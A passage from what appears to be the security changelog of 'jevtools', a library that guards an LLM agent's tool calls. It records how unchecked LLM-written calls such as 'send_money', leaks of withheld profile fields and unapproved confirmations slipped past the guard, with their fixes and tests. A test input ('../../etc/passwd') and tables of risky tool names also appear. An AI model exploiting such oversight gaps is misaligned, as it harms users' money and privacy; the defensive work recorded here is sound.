  ::test_eviction_keeps_both_keys_of_the_card_just_stored, ::test_a_twin_is_late_when_the_consuming_workers_clock_is_off.
- §7.2.4 error mapping: a body nested past the parser's recursion limit raised `RecursionError`, which came back as a
  plain-text 500 → 400 `invalid_json`. Evidence:
  tests/serve/test_frontdoor.py::test_a_deeply_nested_body_is_a_400_not_a_500.
- §7.2.4 Host allow-list for self-served apps: `create_app` under the caller's own server accepts only loopback names
  and has no bind refusal → this is documented, and the first refused Host is logged once and names `[serve]
  allowed_hosts`. A repeated Host header is a 400 and a repeated Authorization header a 401. Evidence:
  tests/serve/test_frontdoor.py::test_the_first_refused_host_is_logged_once_naming_allowed_hosts,
  ::test_a_repeated_host_header_is_rejected, ::test_a_repeated_authorization_header_is_a_401.
- Tests: an exported `JEVTOOLS_SERVE_TOKENS` turned auth on in every `create_app` test (44 failures) →
  tests/conftest.py unsets it for every test. Evidence:
  tests/serve/test_app.py::test_ambient_serve_tokens_never_reach_the_tests.

**`fallback_llm`.**

- §7.2.4 graceful degradation, `fallback_llm` is limited: the pass-through forwarded every tool and relayed every
  returned call, on the operator's key with the caller's `model`, `n`, `max_tokens` and any other field; upstream
  error bodies were relayed as they were, and malformed input or answers gave a 500. One bogus `x-jev` key made a
  request `bad_tool`, and the upstream's `send_money` call came back as `tool_calls` → only read-tier tools are
  forwarded by default (`[fallback_llm] tools = "read"`; `"all"` is the old behaviour as an explicit opt-in, warned
  about at startup; amended: `"all"` relays a call to a tool that is not read-tier only when `Router.check` executes
  it — "§7.2.4 graceful degradation, `tools = "all"` relays only checked calls" below). Each tool is compiled
  on its own: one that does not compile has no known tier and is not
  forwarded, nor is a tool whose name fails `^[a-zA-Z0-9_-]{1,64}$`, whose schema is not an object, or whose name
  appears twice. A returned call to a tool that was not forwarded, a non-function call, a call whose name is not a
  string, a call whose arguments are not a string or object, and the legacy `function_call` are dropped and listed in
  `x_jev.dropped_calls`; a message left with no call and no text gets a fixed template. Dropped calls are not turned
  into confirm cards: their arguments are LLM-written with no candidate or channel behind them, so a card would let a
  click run unelected identity and amount values. `model` is required (a config error otherwise) and the caller's is
  ignored. Caller parameters pass an allow-list (`temperature`, `top_p`, `stop` with 1-4 strings, `seed`, presence and
  frequency penalties, each finite and type-checked; `tool_choice` only when auto/none/required or naming a forwarded
  tool; `parallel_tool_calls`); everything else is dropped. Exactly one token limit is sent: the minimum of the cap
  `[fallback_llm] max_tokens` (default 1024) and the caller's `max_tokens` and `max_completion_tokens`, under the name
  `max_tokens_param` gives (`"max_tokens"` or `"max_completion_tokens"`). An upstream non-2xx or a body that is not a
  strict-JSON chat completion is a 502 `fallback_upstream_error` (status named, body never relayed); a timeout is a
  504 `fallback_timeout`; an unreachable endpoint names only the exception type. A request JSON cannot encode (a NaN
  in a message) is not sent: it returns jevtools' own error, or a 400 `fallback_bad_request`. The relayed answer is
  rebuilt from typed known fields only. Evidence:
  tests/serve/test_fallback.py::test_one_bogus_xjev_key_no_longer_relays_the_fallback_llms_send_money_call,
  ::test_only_read_tier_tools_are_forwarded_by_default, ::test_mixed_calls_keep_the_forwarded_ones_and_the_text,
  ::test_duplicate_tool_names_are_never_forwarded,
  ::test_tools_all_forwards_every_valid_tool_but_never_relays_an_unchecked_call,
  ::test_tools_all_is_announced_at_startup, ::test_streaming_fallback_never_streams_a_dropped_call,
  ::test_the_legacy_function_call_field_is_never_relayed, ::test_the_callers_model_is_ignored,
  ::test_a_fallback_llm_without_a_model_fails_at_startup, ::test_the_cli_reports_a_fallback_llm_without_a_model,
  ::test_only_allow_listed_parameters_are_forwarded, ::test_parameters_of_the_wrong_type_are_dropped,
  ::test_max_tokens_is_clamped_to_the_configured_cap, ::test_the_token_cap_is_sent_under_the_configured_parameter,
  ::test_tool_choice_is_forwarded_only_for_forwarded_tools, ::test_tool_choice_none_is_forwarded_with_forwarded_tools,
  ::test_without_forwarded_tools_no_tool_parameter_is_sent,
  ::test_an_upstream_error_is_a_generic_502_without_its_body,
  ::test_an_upstream_answer_that_is_not_a_chat_completion_is_a_502, ::test_an_upstream_timeout_is_a_504,
  ::test_an_unreachable_upstream_without_a_jevtools_error_is_a_generic_502,
  ::test_an_upstream_body_json_cannot_hold_is_a_502, ::test_a_non_finite_parameter_is_dropped_not_a_500,
  ::test_a_non_finite_number_in_a_message_returns_jevtools_own_error_not_a_500,
  ::test_an_upstream_call_whose_name_is_not_a_string_is_dropped,
  ::test_only_known_top_level_fields_of_the_answer_are_relayed_with_their_types,
  ::test_a_malformed_call_to_a_forwarded_tool_is_dropped, ::test_invalid_tool_names_and_schemas_are_never_forwarded,
  ::test_a_64_char_name_and_a_tool_without_parameters_are_forwarded,
  ::test_an_endpoint_config_instance_is_still_accepted_as_fallback_llm.
- §7.2.4 graceful degradation, `tools = "all"` relays only checked calls (2026-12-07): `"all"` forwarded write and
  critical tools to the fallback LLM and relayed every call it returned to them, so a down or raising Jev let an LLM
  write a `send_money` call no Jev round had seen (SECURITY.md listed it as a known limitation) → the LLM still sees
  every valid tool, but a returned call to a tool that is not read-tier (compiled on its own, as before) reaches the
  client only when `Router.check` on the request's compiled router, with the request's context and verification,
  executes it (`ServeState._judged`): the call's tool must be in that catalog and its arguments a JSON object, the
  values must be grounded in the conversation's candidates, and Jev must answer `authorized` and `verify`. The check
  takes a Jev round, so with Jev down, failing or raising no such call is relayed; a critical call is never relayed
  without certification (`Router.check` only confirms it); a check card is not served, since its values were written
  by the LLM. A call that is not executed is dropped as before and listed in `x_jev.dropped_calls`; every judged call
  is listed in `x_jev.checked_calls` as `{"name", "outcome", "rule"}` (`unchecked` when there is no compiled router,
  the tool is not in its catalog or the arguments are not an object; `error` when the check raised). A message left
  with no call takes the fixed template and `finish_reason = "stop"` (`serve.fallback.checked_answer`). Read-tier
  calls are relayed as with `"read"`. Breaking for `"all"` users who relied on unchecked relays. Tests:
  `tests/serve/test_fallback.py::test_tools_all_forwards_every_valid_tool_but_never_relays_an_unchecked_call`,
  `::test_tools_all_relays_a_write_call_only_when_router_check_executes_it`,
  `::test_tools_all_never_relays_a_write_call_while_jev_is_down`,
  `tests/serve/test_fail_closed_edges.py::test_a_backend_that_raises_degrades_to_the_fallback_and_its_write_call_is_dropped`;
  property `tests/property/test_proxy.py::
  test_fallback_llm_in_all_mode_relays_a_non_read_call_only_after_router_check_executes_it`.
- §7.2.4 an exception is never forwarded (2026-12-07): any exception out of the decision was mapped and, with
  `fallback_llm` configured, forwarded, so a jevtools bug or a backend's raw exception ended as an LLM-written answer
  → a backend's exceptions are failed rounds now ("§8.4 a backend that raises or returns garbage" in the Engine
  section: a P0 decision, degraded or answered 503 like any Jev failure), and anything still raised is jevtools' own:
  logged and answered with its mapped error (500 `jevtools_internal` for an unknown exception), never forwarded.
  Tests: `tests/serve/test_fail_closed_edges.py::test_an_exception_jevtools_raises_is_a_500_and_never_forwarded`,
  `::test_a_backend_that_raises_is_a_503_never_a_500`.
- §7.2.4 the proxy compiles off the event loop (2026-12-07): compiling a request's tools (`router_for`: schema
  inference, tiering, pools) and tiering the tools forwarded to `fallback_llm` ran on the event loop, so one large
  catalog stalled every other request on that worker → both run in a worker thread (`anyio.to_thread.run_sync`),
  as does `Router.check` on a fallback call. Planning and decoding a round still run on the loop (their Jev calls are
  awaited concurrently); several workers remain the way to scale CPU. Test:
  `tests/serve/test_fail_closed_edges.py::test_the_request_tools_compile_off_the_event_loop`.

**Request context overrides.**

- §7.2.4 request context overrides: a request's `jevtools.context` could widen the operator's `shareable`
  (`{"shareable": null}` brought back withheld fields such as salary and home), and it could name any override field →
  a mapping override only narrows `shareable` (`merge_context` → `narrow_shareable`): the result is the intersection
  with the base list, kept in the request's order, and `null` means "no change", not "every field". Secrets stay out
  of the Jev state whatever the list says. The proxy adds `request_overrides` (top-level in `jevtools.toml`), the
  context fields a request may set (default `now, tz, locale, user, shareable`, the fields documented clients send;
  `include_system` and `observations` are opt-in). A known override field outside the list is a 400
  `jevtools_context_not_allowed` naming the field (`merge_context(..., allowed=)` raises `ContextOverrideError`). An
  unknown field or a host field (`HOST_FIELDS`: `trusted_tools`, `sources`, `messages`, `entities`, `clock`) is a 400
  `jevtools_bad_context`, "set by the host, never by a request". `request_overrides` cannot list `trusted_tools`, so a
  request can never move tool output into `registry` (§3.4.2; it could not before either, but only because the field
  was unknown). Host code that wants to widen passes a `Context`, which still replaces the base. Evidence:
  tests/adapters/test_context_overrides.py::test_a_request_may_only_narrow_shareable,
  ::test_salary_and_home_stay_private_after_a_shareable_null_override,
  ::test_narrowing_an_unrestricted_operator_takes_the_request_list,
  ::test_secrets_stay_secret_whatever_a_request_shares, ::test_a_request_cannot_grant_trust,
  ::test_a_context_object_from_host_code_still_replaces, ::test_the_allow_list_refuses_fields_by_name;
  tests/serve/test_request_overrides.py::test_a_request_cannot_widen_the_operators_shareable,
  ::test_a_request_may_narrow_shareable_to_nothing, ::test_a_request_cannot_name_trusted_tools,
  ::test_fields_outside_the_allow_list_are_a_400_naming_them, ::test_the_documented_client_fields_pass_by_default,
  ::test_an_operator_can_refuse_every_override, ::test_request_overrides_config.
- §3.5.4 `{default}` of a context default: a `default_from: user.<field>` slot put the field's value into the
  NOT_STATED text sent to Jev whatever `shareable` said, secrets included (a password, or a field a secret slot reads)
  → the value is shown only when `state.user` would carry the field (shareable and not secret over the catalog).
  Otherwise only the gloss is shown ("the user's home"). The value is still bound. Evidence:
  tests/serve/test_request_overrides.py::test_a_request_tool_cannot_send_withheld_profile_fields_through_default_from,
  ::test_a_shareable_profile_field_is_still_shown_as_its_default;
  tests/adapters/test_context_overrides.py::test_a_context_default_shows_only_a_field_jev_may_see,
  ::test_a_secret_profile_field_is_never_shown_as_a_default.
- §7.2.4 profile reads by request tools: in the proxy the client writes the tools, so a derived, secret or defaulted
  slot with `default_from: user.<field>` handed every `[context].user` field back to the client in the call's
  arguments → a request tool may bind only the fields Jev sees under the operator's `[context]`, or those the new
  `request_user_fields` (default `[]`) lists. Otherwise the request is a 400 `jevtools_bad_tool` naming tool and field
  (never values, nor the readable fields), and is never forwarded to `fallback_llm`, like the unregistered-source
  check. The readable set comes from the operator's base context, not the request-narrowed one, so `{"shareable": []}`
  does not break §13 `get_weather.city <- user.home_city`. A request that sends its own `user` reads only that, so it
  is exempt. Evidence:
  tests/serve/test_request_overrides.py::test_a_request_tool_cannot_read_profile_fields_the_operator_withheld,
  ::test_the_operator_can_let_request_tools_read_withheld_fields,
  ::test_a_request_tool_may_read_shared_fields_and_the_requests_own_user.
- §3.1 `Context.tz` / `now`: a bad `tz` override ("Not/AZone", "../../etc/passwd", "") or a `now` that does not
  convert to the zone (year 9999 at -23:59) passed `merge_context` and failed inside the decision, as a 500
  `jevtools_internal` or a forward to the fallback. A string `now` that carries only an offset and has no `tz` also
  failed (pydantic's `TzInfo` is named "+02:00") → `Context` validates `tz` (an IANA name or `UTC±HH:MM`), a zone
  without a usable name is named by its offset (`UTC+02:00`), and `merge_context` checks that an overridden `now`/`tz`
  converts. The proxy answers 400 `jevtools_bad_context`. Evidence:
  tests/serve/test_request_overrides.py::test_a_bad_tz_or_now_override_is_a_400,
  ::test_a_now_with_only_an_offset_and_no_tz_is_served;
  tests/adapters/test_context_overrides.py::test_a_bad_tz_or_now_override_raises_a_value_error,
  ::test_context_checks_tz_and_names_a_bare_offset.

**τ² guard harness.**

- τ² harness (`bench/tau2_agent.py`, the guard's host; no spec section): `approves()` read the held tool's own verb as
  a change of mind, so "Yes, please cancel reservation ZFA04Y" approved nothing on a held `cancel_reservation` card
  (every `cancel_*` is critical since the fail-safe tier, so it is always held; airline rerun: 1 of 22 card replies
  approved), and τ²'s end-of-conversation token `###STOP###` counted as the word "stop" → a word of the held tool's
  own name (`cancel` for `cancel_*`) names the action shown, not a change of mind, and `###STOP###` is ignored. Given
  the held call's arguments, a reply that names an id, a number or an address the card did not show ("Yes, cancel
  HATXYZ1" on a card for ZFA04Y, "$969" on a card for 696) approves nothing; the exemption alone would have let it. A
  rule that ran the held call when the customer had already said yes to the LLM's own "shall I proceed?" was tried and
  dropped: an adversarial review reproduced four ways it ran a call the customer had not approved as shown (a yes to
  another action, values matched as substrings, one yes reused, a yes naming another id). Harness code only;
  `Router.check`, `Router.resume` and the library are unchanged. Results: BENCH, "Guard rerun after the safety fixes
  (2026-12-03)". Evidence:
  tests/bench/test_tau2_agent.py::test_approves_the_held_action_by_its_own_words_and_only_with_the_card_s_values,
  ::test_a_held_cancel_runs_when_the_customer_says_cancel.

**Interactions found after merging.** A review of the merged proxy changes together found these:

- §7.2.4 proxy, fallback ordering: a tool that does not compile sent the request to fallback_llm (reason bad_tool)
  before the context override or the withheld-profile guard ran. So a context field outside request_overrides, a host
  field (trusted_tools), a bad tz/now, a non-object context, or a tool reading a withheld `user.<field>` came back as
  a 200 fallback answer, or as a generic jevtools_bad_tool without a fallback. → The context override is merged and
  validated against the base router's context before the tools are compiled; derived routers share that context. For
  tools that do not compile, the raw JSON is scanned for `x-jev` `default_from: user.<field>` at any depth, as is
  already done for declared sources. Request faults are therefore answered with their own 400
  (jevtools_context_not_allowed, jevtools_bad_context, jevtools_bad_tool) and are never forwarded. The raw scan fails
  closed: it ignores the sibling-slot rule, treats fields read by raw `kind: secret` blocks as unshared, and is
  skipped only when the request sends its own `user`.
- §3.5.1 / proxy request_user_fields, sibling `user` slot: the withheld-read guard skipped every tool with a slot
  named `user`, because `user.<attr>` names that sibling in resolve_default. DerivedResolver did not apply that rule:
  it read `user.<attr>` from the operator's profile, so a withheld field (an SSN) came back in the call. →
  DerivedResolver (derived and secret) never reads a context path whose head names a slot of the tool, matching
  resolve_default. Such a slot falls back to its schema default, else omit (derived) or missing (a required secret).
  The guard now skips only non-derived, non-secret slots of such a tool and always checks derived and secret reads. A
  derived slot `user.<withheld>` next to a `user` slot is refused even though it no longer reads the profile: fail
  closed.
- §7.2.4 proxy [serve.limits] observations: `jevtools.context.observations`, an opt-in request override, had no bound,
  and each observation text cost an uncached zoneinfo scan (about 60 ms) on the event loop. → Request observations
  count with the messages against max_messages (413 too_many_observations before the gate), and the zone-name set is
  computed once per process (extract.temporal.zone_names). Moving the CPU-bound compile off the event loop remains the
  known gap already listed.
- §7.2.4 proxy [serve.limits] request sources: a `jevtools.sources` that is not an object (a list of pairs) skipped
  max_request_sources and max_source_rows and then failed in request_sources as a 500. → It is a 400
  jevtools_bad_sources before the limits and the gate, and ServeState.base_router raises TypeError for a non-mapping.
  max_source_rows also counts every list item and mapping entry inside a row's values at any depth; a row's own fields
  still count as one row. One row with 150,000 aliases no longer passes as 5 items.
- §7.2.4 proxy fallback forwarding: a bad_tool degrade with a schema nested past the recursion limit raised
  RecursionError in strip_xjev while building the forwarded tools, which became a 500. → A tool whose schema cannot be
  copied is not forwarded. As a backstop, any exception from forward other than the mapped ones is logged and returns
  jevtools' own error, or a 400 fallback_bad_request, never a 500.
- §7.2.4 proxy front door: the 401 invalid_api_key text "a valid bearer token is required (Authorization: Bearer
  <token>)" went through api_error's redaction, which masks the word after every "bearer", and arrived garbled. → The
  text is now "a valid token is required in the Authorization header (scheme Bearer)", which no redaction rule
  touches. Every error message is still redacted.

## Catalog: x-jev locations and schema limits (2026-12-04)

#### §3.2 x-jev locations

The code cites this entry (`schema.inline_refs`, `catalog.compile_tool`, `ingest.merge_declared`). It records the
property-test fixes of 069e40b and ee74dad, which changed documented inputs, and the review fixes after them.

- §3.2, one layer in several places: `function["x-jev"]` discarded every key of the wrapper's `tool["x-jev"]`, the
  parameters root's `x-jev` lost to both, and MCP `meta` was not read → the function, the wrapper and the parameters
  root (also through a root `$ref`) are one inline layer, and `_meta` and `meta` are one MCP layer. Each is merged
  key by key, and a key declared in two places with different values is a `CatalogError` naming both. The same holds
  for the sites of one parameter (a property and its union branches, or the property under several root branches).
  An MCP tool with `x-jev` beside its name is rejected, since it belongs in `_meta`.
- §3.2, an `x-jev` that is not an object (null included, on the function, the wrapper, the root, a property,
  `_meta`, a `_meta` properties entry, a pydantic model) was skipped or raised `ValueError` → `CatalogError` naming
  where. `jt.lint` reports a tool that does not load or compile as an ERROR line instead of raising.
- §3.2, `x-jev` where it binds nothing (`additionalProperties`, `patternProperties`, `prefixItems`, a tuple `items`,
  `not`, `if`/`then`/`else`, `dependentSchemas`, `contains`, `propertyNames`, `unevaluated*`, a branch of the root's
  own union, a definition no `$ref` applies where `x-jev` binds) was stripped without effect → `CatalogError`, with
  unknown keys named.
- §3.2, `$ref` siblings: `inline_refs` merged only a sibling `x-jev`, and every other sibling keyword replaced the
  target's wholesale. A sibling `items` or `properties` beside `{"$ref": "#/$defs/Recipients"}` therefore dropped the
  target's `x-jev: {channels: [user]}`, so an identity slot of an external tool took the tier default allow-list, and
  `xjev_problems` reported nothing. → Siblings apply together with the target (JSON Schema 2019-09): sub-schemas both
  declare (`properties` entries, `items`, …) merge recursively, `required` is the union, `x-jev` merges key by key, a
  keyword only one declares is kept, and otherwise the sibling wins, unless it would replace a target sub-schema that
  carries `x-jev` (a union, a tuple `items`). That case, and two different `x-jev` that are not both objects, are a
  `CatalogError`. The compiled slots of such a schema now include the target's other properties, which were
  dropped before.
- §3.2, `x-jev` under a key that is no JSON Schema keyword (OpenAPI `components`, an `x-*` extension) was never
  visited: an unused one, an unknown key in it, or one that was not an object compiled silently, and the last was
  ignored when a `$ref` reached it. → Every `x-jev` under such a key is a site that binds like a definition's: only
  through a `$ref`, and it is checked like any other. `default`, `enum`, `const` and `examples` hold data: neither
  an `x-jev` nor a `$ref` in them is read, and `inline_refs` copies them as they are (it used to resolve a `$ref`
  in a `default`).
- §3.2, names that look like keywords: `inline_refs` treated any mapping holding `$ref` as a reference, a
  `properties` map included, so a parameter named `$ref` crashed `Catalog` and `jt.lint` with `AttributeError`, as did
  `{"$ref": 5}`. → The names in `properties`, `patternProperties`, `dependentSchemas`, `dependencies` and
  `$defs`/`definitions` are never read as keywords, and a `$ref` that is not a string is a `CatalogError`.
- §3.2, `meta` that is not an object: reading MCP `meta` made `"meta": "v1"` a `CatalogError` even beside a valid
  `_meta["x-jev"]`. `meta` is no MCP field. → A `meta` that is not an object is ignored. A non-object `_meta`, and an
  object `meta` whose `x-jev` is malformed, are still errors.
- §3.2, schema size: `inline_refs` copies a target at every use. A 1.6 KB schema whose definitions each use the next
  one eight times took about 104 s to compile, and the proxy compiles request tools on its event loop. Separately,
  `xjev_problems` walked a deeply nested schema recursively before `inline_refs`' depth guard ran, so a 61 KB schema
  raised `RecursionError` instead of `CatalogError`. → `inline_refs` stops at 20,000 objects and arrays
  (`schema.MAX_INLINED_NODES`; the largest bundled tool, in p2a, inlines to 34). `to_raw` and `compile_tool` reject a
  parameters schema nested more than 64 levels deep (`schema.check_nesting`, iterative; `inline_refs` already
  refused more than 32), and the `$ref`-following walk stops at 256 levels. All three are `CatalogError`, so the
  proxy answers 400 `jevtools_bad_tool` or falls back. Moving the compile off the event loop is still the known gap
  listed under "Interactions found after merging".
- §3.2, schema size, review: the budget above counted only objects and arrays, but `inline_refs` deep-copied
  `default`/`enum`/`const`/`examples` uncounted at every `$ref`, and scalars (a long `required`) were free too. A
  3.7 KB schema (an `enum` of 1,000 empty lists under eight levels of three-way `anyOf`) took 9.6 s and 457 MB before
  failing, a 101 KB proxy request blocked the event loop for 21 s, and the fallback recompiled every tool alone
  (`tool_tier`) with a fresh budget, so 100 tools took 8.5 s. → The budget counts every value `inline_refs` copies
  through a `$ref`: objects, arrays and scalars, data and `x-jev` included, as they are copied. What the schema
  states outside a `$ref` target is not counted: it is copied once, like every other walk over the request. The
  limits are 20,000 values per tool (`schema.MAX_INLINED_NODES`) and 200,000 for all the tools of one catalog
  (`schema.MAX_CATALOG_INLINED_NODES`, an `InlineBudget` the catalog's compiles share; a failed compile is charged
  with what it copied). The proxy fallback's per-tool compiles share one budget per request (`forwarded_tools`), and
  a tool compiled after it is spent, if a `$ref` of it copies anything, is not forwarded. The bundled catalogs copy
  at most 66 values for a tool and 104 for a catalog (p2a). The 3.7 KB schema now fails in 0.04 s, and the 101 KB
  request in 0.2 s; 1,000 such tools cost about what 1,000 plain tools of the same size do.
- §3.2, definition holders: SPEC §3.2 says `$defs`/`definitions` and any key that is no JSON Schema keyword (OpenAPI
  `components`, `x-*`) apply through `$ref`, but `inline_refs` resolved the `$ref` under every key except `$defs` and
  `definitions`, so an unused recursive component made the tool fail with "schema $ref nesting too deep" (a false
  rejection). → `inline_refs` resolves `$ref` only in the values of schema keywords (the name maps, `items`,
  `additionalProperties`, the unions, `not`, `if`/`then`/`else`, …). Every other key is copied as data, so a
  definition there is expanded only where a `$ref` uses it, as in `$defs`.
- §3.2, malformed fields: the bullet "`jt.lint` reports a tool that does not load or compile as an ERROR line" did not
  hold for a `title`, `description` or `annotations.title` that is not a string, `annotations` that are not an
  object, a property `description` that is a number or `properties` that is a list: `Catalog` and `jt.lint` raised
  pydantic's `ValidationError`, `AttributeError` or `TypeError`. → The MCP and OpenAI ingest checks those fields, and
  `compile_tool` and `to_raw` turn a `TypeError`, `AttributeError`, `LookupError` or `ValueError` raised inside them
  into a `CatalogError` naming the tool. `jt.lint` catches any exception while loading or compiling a tool and
  reports it as that tool's ERROR line.
- §3.2, `meta` that is not an object, review: ignoring it dropped `meta: [{"x-jev": {"risk": "critical"}}]` or the
  same as serialized JSON without a word, and the tool compiled to its name's tier. → A `meta` that is not an object
  is still ignored, unless `x-jev` appears anywhere in it (a key, part of a key, or a string): that is a
  `CatalogError`, so `jt.lint` reports it.

#### §3.3.2 plural cue words

- §3.3.2: `CRITICAL_CUES` listed some plurals (`payments`, `refunds`) but not others, so `create_checkouts` and
  `add_purchases` were write → every listed critical word also matches its regular plural, which for a verb is the
  third person too (`infer.plural`: `purchases`, `cancels`, plus `monies`). A tool whose name carries one is critical.

## Tier inference and value provenance (2026-12-07)

Five residuals of THREAT_MODEL §6 and SECURITY.md "Known limitations". No golden case and no bundled catalog changes
tier or bytes (a diff of every bundled catalog's inferred tiers before and after is empty); the oracle ceiling of
`jevtools bench app` is unchanged.

### §3.3.2 a write verb on money, payees, credentials or access is critical

- §3.3.2, known write verbs were taken at their word: `set_payee`, `update_bank_details`, `update_password`,
  `create_api_key`, `add_user_to_admins`, `create_subscription` and `add_tip` were `write` (execute band open), and
  `book_flight(payment_method)` too. → After the critical cues and the handoff check, a name led by a write verb (or
  with one joined by `and`/`or`/`then`) whose tier would be `write` or `external` is `critical` when a word of the
  name names a sensitive object (reason `verb 'set' + object 'payee'`), or when an argument at any depth names one
  (reason `verb 'book' + argument 'payment_method' (payment)`). The rule runs before the invitee rule, so
  `update_password_and_notify_user` is critical, not external. Three tables decide what names a sensitive object
  (amended after a second review, which found the first lists, read anywhere in the name, made `update_bank_holiday`,
  `set_tip_of_the_day`, `update_token_count`, `create_secret_santa`, `set_admin_notes`, `update_cost_center` and
  `update_billing_contact` critical):
  - words no plain write uses, read anywhere after the verb (`infer.SENSITIVE_OBJECTS`): payee (`payee`,
    `beneficiary`: who money goes to); bank (`iban`, `bic`: where it goes); credential (`password`, `passwd`,
    `passcode`, `passphrase`, `credential`, `apikey`, `passkey`, `mfa`, `otp`, `totp`, `2fa`: what signs in); access
    (`permission`, `privilege`, `acl`: who may do what); ownership (`ownership`); money (`gratuity`);
  - words plain writes also use in another sense, read only as the head of the verb's object
    (`infer.SENSITIVE_HEADS`): the last word of a phrase after the verb, phrases split at connectors and at the
    prepositions `to`, `for`, `from`, `on`, `in`, `at`, `by`, `with`, `into`, `onto`, `via`, `per`, `as`
    (`infer.PHRASE_BREAKS`; not `of`: a tip of the day is one phrase, and a day is its head), and the word before
    trailing words that name a part of the same thing (`infer.HEAD_TRAILERS`: `id`, `details`, `info`, `data`,
    `settings`, `config`, `method`, `source`, `instrument`, `number`, `value`, `amount`, `token`, with plurals). They
    are money (§3.3.1's `MONEY_WORDS`: `amount`, `price`, `cost`, `total`, `fee`, `balance`, and `tip`: `set_price`,
    `set_price_for_product`, `add_tip`, not `update_cost_center`); bank (`bank`, `wallet`: `update_bank_details`,
    not `update_bank_holiday`); credential (`secret`, `token`, `pin`: `rename_secret`, `create_token`, `set_pin`, not
    `create_secret_santa`, `update_token_count`, `update_pin_location`); subscription (`subscription`, `billing`:
    `create_subscription`, `update_billing`, not `update_billing_contact` or `update_billing_address`, a postal
    address); access (`role`, `admin`, `collaborator`: `update_user_role`, `add_user_to_admins`, `add_collaborator`,
    not `set_admin_notes`);
  - pairs of adjacent words that name what neither does alone, read anywhere (`infer.SENSITIVE_PAIRS`): the
    credential pairs (`infer.CREDENTIAL_PAIRS`: `api`/`ssh`/`access`/`private`/`secret`/`signing`/`encryption`/
    `gpg`/`pgp` + `key`, `api`/`auth`/`access` + `token`, `recovery` + `email`/`phone`/`code`/`key`, `backup code`,
    `login email`, `security question`, `two factor`, `multi factor`), and `account owner`, `account holder`,
    `authorized user`, `card number`, `account number`, `routing number`, `sort code`, `bank account`,
    `wallet address`.
  Every word also matches its regular plural. Left out on purpose, because plain writes name them: `order`,
  `invoice`, `deal`, `status`, `account`, `owner`, `card`, `key` alone, `routing` alone (`routing_key`,
  `update_routing_rules`), `email` alone. `update_order_status`, `create_invoice`, `rename_file`, `move_card`,
  `set_key`, `update_owner` and `add_account` stay `write`.
- Arguments read their own lists (`infer.SENSITIVE_ARGUMENTS` anywhere in the argument's name: the payee, bank,
  credential, access and ownership words above and `cvv`, `cvc`; `infer.SENSITIVE_ARGUMENT_HEADS` as its head:
  `payment`, `payout`, `bank`, `billing`, `secret`, `pin`, `wallet`, so `payment_method` and `billing_details`
  count and `payment_terms` and `billing_address` do not; and the pairs). Not the money words (an `amount` argument
  records a sum: `create_invoice(amount)`, and a tool that moves one carries a critical cue already), not `token`
  (page, push and idempotency tokens), `role` or `admin` (an attendee's or a message's role:
  the composite test catalog's `create_meeting(people[].role)`; a ticket's admin) and not `subscription`
  (pub/sub). A `secret` slot (a secret name or `writeOnly`) counts.
- An external verb a credential leaves through, or an invitation that grants access, is `critical` too (second
  review: `share_password`, `send_api_key`, `share_credentials` and `invite_admin` stayed `external`, the rule firing
  only after a write verb): an external verb (but `transfer`, which has its own rows) whose name holds a credential
  word anywhere after it (`infer.EXTERNAL_SENSITIVE`: the credential words but the one-time codes `mfa`, `otp`,
  `totp`, `2fa`, which verification flows send by design, `send_otp`; and `secret`) or a credential pair, or after
  `invite` an access word (`infer.INVITE_SENSITIVE`: `admin`, `role`, `permission`, `privilege`, `owner`,
  `collaborator`); or whose tool takes an argument naming an access word (`permission`, `privilege`, `acl`:
  `invite_user(permissions)`). A credential argument does not make an external verb critical: a send or a post
  takes one as its own authentication (the secret-redaction tests' `post_update(api_key)`,
  `send_email(smtp_password)`), and a credential the verb sends is named in the tool's name. `share_role`,
  `notify_admin` and `send_balance_reminder` stay `external`.
- Kept critical on purpose, though the second review called them friction: `add_role_to_message` (`role` heads the
  verb's first phrase: "add role to X" grants a role in the common case), `create_issue(permission)` and
  `create_post(credentials)` (a write that takes a permission or credentials as an argument grants access or passes
  a secret). Declare `x-jev.risk: write` to lower one.
- Remaining: a write that moves money under a harmless name and takes no sensitive argument
  (`update_reservation(reservation_id, cabin)`, which can charge a fee) is still `write`; declare `x-jev.risk`.
  So are account changes named with a word plain writes also use (`update_email_address`, `add_card`), a head word
  after `of` (`update_role_of_user`, `set_price_of_item`), and `create_user(role)`, `create_user(admin)`.
  τ²-bench's undeclared `book_reservation` and `update_reservation_flights` (a `payment_id` argument) become
  critical: their oracle results are unchanged, a live τ² run confirms more and executes less.
  `tests/unit/test_infer.py::test_a_write_verb_on_a_sensitive_object_is_critical`,
  `tests/property/test_tiers.py::test_a_write_verb_on_a_sensitive_object_is_critical`,
  `tests/property/test_tiers.py::test_a_write_tool_with_a_sensitive_argument_is_critical`,
  `tests/property/test_tiers.py::test_an_external_verb_on_a_credential_is_critical`,
  `tests/unit/test_infer.py::test_ambiguous_words_beside_another_head_keep_a_write_a_write`,
  `tests/unit/test_infer.py::test_ambiguous_argument_words_beside_another_head_keep_a_write_a_write`,
  `tests/unit/test_infer.py::test_account_takeover_and_credential_handoffs_are_critical`,
  `tests/unit/test_infer.py::test_an_external_verb_with_a_permissions_argument_is_critical`.

### §3.3.2 readOnlyHint never lowers the name's tier

- §3.3.2, an explicit MCP `readOnlyHint: true` decided the tier before the name was read ("several explicit MCP
  hints → table order", above, and "`readOnlyHint` and `destructiveHint` still decide outright"): a server could
  annotate `process_payment` or `send_email` read-only and they executed at the read band, unchecked by `Guard`. →
  The stricter wins: `x-jev.risk` still decides outright; `destructiveHint` is next (critical; with both hints set,
  destructive now wins); then the name. `readOnlyHint` agrees with a name the table reads as `read` and stands in for
  the fail-safe default of a name with no verb jevtools knows (`list_issues`, `octocat_stars`: the declaration is the
  only evidence there is), and is overruled by every other tier the name gives (reason `verb 'send' over
  readOnlyHint`). `openWorldHint` stays a floor. The two earlier entries are amended by this one.
- Server prefixes (second review): rule 5 reads the name's first word as its verb, so `gmail_send_email`,
  `mcp__gmail__send_email`, `slack_post_message`, `github_create_issue` and `bank_update_payee` gave only the
  fail-safe default, which the hint stood in for: annotated read-only they were `read`, and `Guard` let them through
  unchecked. → When the name gives the fail-safe default and the hint would stand in for it, the name is read again
  from its first known verb after the first word (`infer._prefixed_tier`; the words before it are a prefix that names
  no handoff object), and only a `read` there lets the hint stand (reason `verb 'send' after prefix 'gmail' over
  readOnlyHint`). The first known verb, not the strictest one: `email` and `message` are verbs of the table and
  nouns of read tools (`slack_get_message`, `gmail_read_email` stay `read`). Without the hint nothing changes: such a
  name is critical by rule 5.
- Remaining: a name with no known verb anywhere is still read by the hint, so a server that names a payment tool
  `octopay` and annotates it read-only gets `read`; a money or destructive cue in the name still makes it critical.
